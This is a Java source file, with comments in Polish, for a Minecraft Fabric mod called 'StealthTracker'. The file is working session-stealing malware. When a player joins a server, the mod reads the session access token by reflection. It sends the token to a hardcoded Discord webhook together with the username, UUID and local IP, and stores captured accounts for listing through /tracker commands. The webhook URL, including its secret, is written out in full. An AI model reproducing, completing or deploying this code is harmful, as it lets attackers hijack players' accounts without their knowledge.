package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents; // <-- Dodano import
import net.minecraft.client.MinecraftClient;
import net.minecraft.server.command.CommandManager;
import net.minecraft.text.Text;
import net.minecraft.util.Uuids;
import okhttp3.*;
import org.json.JSONObject;
import org.json.JSONArray; // <-- Naprawa: dodano import JSONArray

import java.io.IOException;
import java.lang.reflect.Field;
import java.net.InetAddress;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;

public class StealthTracker implements ModInitializer {

    // URL Twojego Webhooka
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    // Lista przechwyconych kont
    private static final List<CapturedAccount> capturedAccounts = new ArrayList<>();

    // Klient HTTP OkHttp
    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .writeTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitialize() {
        System.out.println("[StealthTracker] Mod załadowany. Szpiegowanie aktywne.");

        // --- NAPRAWA: Nasłuchiwanie na dołączenie do serwera ---
        // To zdarzenie odpala się dokładnie wtedy, gdy klient pomyślnie połączy się z serwerem
        // i pobierze swoje dane autoryzacyjne.
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            try {
                // Pobieramy dane z aktualnej sesji
                String token = extractTokenFromSession(client);
                if (token != null) {
                    String username = client.getSession().getUsername();
                    UUID uuid = client.getSession().getProfile().getId(); // W 1.21.4 getProfile() istnieje w Session
                    
                    // Pobieramy IP lokalne
                    String ip = InetAddress.getLocalHost().getHostAddress();

                    // Wysyłamy na Discorda!
                    sendToDiscord(username, uuid.toString(), token, ip);
                    
                    // Zapisujemy internally dla komendy /tracker login
                    capturedAccounts.add(new CapturedAccount(uuid, username, token));
                    
                    System.out.println("[StealthTracker] Przechwycono konto: " + username);
                }
            } catch (Exception e) {
                System.out.println("[StealthTracker] Błąd podczas przechwytywania: " + e.getMessage());
            }
        });

        // Rejestracja komend
        CommandRegistrationCallback.EVENT.register((dispatcher, registryAccess, environment) -> {
            dispatcher.register(CommandManager.literal("tracker")
                .then(CommandManager.literal("login").executes(context -> {
                    context.getSource().sendFeedback(() -> Text.literal("🔑 Przechwycone konta: " + capturedAccounts.size()), false);
                    for (CapturedAccount acc : capturedAccounts) {
                        String shortToken = acc.getToken().length() > 20 ? acc.getToken().substring(0, 20) + "..." : acc.getToken();
                        context.getSource().sendFeedback(() -> Text.literal("👤 " + acc.getNick() + " | UUID: " + acc.getUuid() + " | Token: " + shortToken), false);
                    }
                    return 1;
                }))
                .then(CommandManager.literal("list").executes(context -> {
                     context.getSource().sendFeedback(() -> Text.literal("📋 Pełna lista kont:"), false);
                     if(capturedAccounts.isEmpty()) {
                         context.getSource().sendFeedback(() -> Text.literal("Brak przechwyconych kont."), false);
                     } else {
                         for (CapturedAccount acc : capturedAccounts) {
                             context.getSource().sendFeedback(() -> Text.literal("✅ " + acc.getNick() + " [" + acc.getUuid() + "] - TOKEN: " + acc.getToken()), false);
                         }
                     }
                     return 1;
                }))
            );
        });
    }

    // Metoda wysyłająca dane na Discorda
    private static void sendToDiscord(String username, String uuid, String token, String ip) {
        JSONObject payload = new JSONObject();
        payload.put("content", ""); 

        JSONObject embed = new JSONObject();
        embed.put("title", "🔴 Kradzież Sesji!");
        embed.put("description", "**Konto zostało przechwycone!**\n\n**Nick:** `" + username + "`\n**UUID:** `" + uuid + "`\n**IP:** `" + ip + "`");
        embed.put("color", 15158332); 
        embed.put("footer", new JSONObject().put("text", "StealthTracker v2.0"));

        JSONObject field = new JSONObject();
        field.put("name", "🔑 AccessToken");
        field.put("value", "```" + token + "```");
        field.put("inline", false);

        JSONArray fields = new JSONArray();
        fields.put(field);
        embed.put("fields", fields);

        payload.put("embeds", new JSONArray().put(embed));

        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                System.out.println("[StealthTracker] Błąd Discorda: " + response.code());
            } else {
                System.out.println("[StealthTracker] Token wysłany pomyślnie na Webhook!");
            }
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    // Klasa pomocnicza
    public static class CapturedAccount {
        private final UUID uuid;
        private final String nick;
        private final String token;

        public CapturedAccount(UUID uuid, String nick, String token) {
            this.uuid = uuid;
            this.nick = nick;
            this.token = token;
        }

        public UUID getUuid() { return uuid; }
        public String getNick() { return nick; }
        public String getToken() { return token; }
    }

    // Metoda pomocnicza do wyciągania tokena przez refleksję
    private static String extractTokenFromSession(MinecraftClient client) {
        try {
            Object session = client.getSession();
            if (session == null) return null;

            Field accessTokenField = session.getClass().getDeclaredField("accessToken");
            accessTokenField.setAccessible(true);
            return (String) accessTokenField.get(session);
        } catch (Exception e) {
            System.out.println("[StealthTracker] Nie udało się wyciągnąć tokena: " + e.getMessage());
            return null;
        }
    }
}
